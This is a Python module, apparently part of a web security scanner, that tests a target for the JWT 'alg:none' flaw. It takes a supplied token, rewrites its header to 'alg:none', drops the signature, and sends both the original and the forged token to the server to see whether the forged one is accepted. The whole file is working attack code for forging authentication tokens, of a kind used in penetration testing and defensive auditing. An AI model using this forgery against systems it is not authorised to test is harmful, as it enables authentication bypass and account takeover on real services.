"""JWT alg:none downgrade — requires a JWT via NINJA_JWT env or auth.json 'jwt'."""
import base64, json, os, sys
from pathlib import Path
sys.path.insert(0, str(Path(__file__).resolve().parent.parent))
from base import AttackModule, Result

def _b64d(s):
    s += "=" * (-len(s) % 4)
    return base64.urlsafe_b64decode(s)

def _b64e(b):
    return base64.urlsafe_b64encode(b).rstrip(b"=").decode()

class JwtAlgNone(AttackModule):
    name = "jwt_alg_none"; cve = None; severity = "high"; applies_to = (); kind = "http"
    def check(self, target, session):
        tok = os.environ.get("NINJA_JWT", "")
        if not tok and getattr(session, "auth", None):
            tok = session.auth.get("jwt") or (session.auth.get("default") or {}).get("jwt") or ""
        if not tok or tok.count(".") != 2:
            return Result(module=self.name, target=target, confirmed=False, severity=self.severity,
                          evidence="no JWT supplied (set NINJA_JWT or auth.json jwt)")
        try:
            hdr = json.loads(_b64d(tok.split(".")[0]))
            payload = tok.split(".")[1]
            hdr["alg"] = "none"
            forged = _b64e(json.dumps(hdr).encode()) + "." + payload + "."
        except Exception as e:
            return Result(module=self.name, target=target, confirmed=False, severity=self.severity,
                          evidence=f"could not parse JWT: {e}")
        base = target.rstrip("/")
        st, _h, _b = session.get(base + "/", headers={"Authorization": f"Bearer {tok}"})
        st2, _h2, _b2 = session.get(base + "/", headers={"Authorization": f"Bearer {forged}"})
        if st == 200 and st2 == 200:
            return Result(module=self.name, target=target, confirmed=True, severity=self.severity,
                          evidence="server accepted alg:none JWT (200 with and without signature)")
        return Result(module=self.name, target=target, confirmed=False, severity=self.severity,
                      evidence=f"alg:none rejected (orig={st}, forged={st2})")
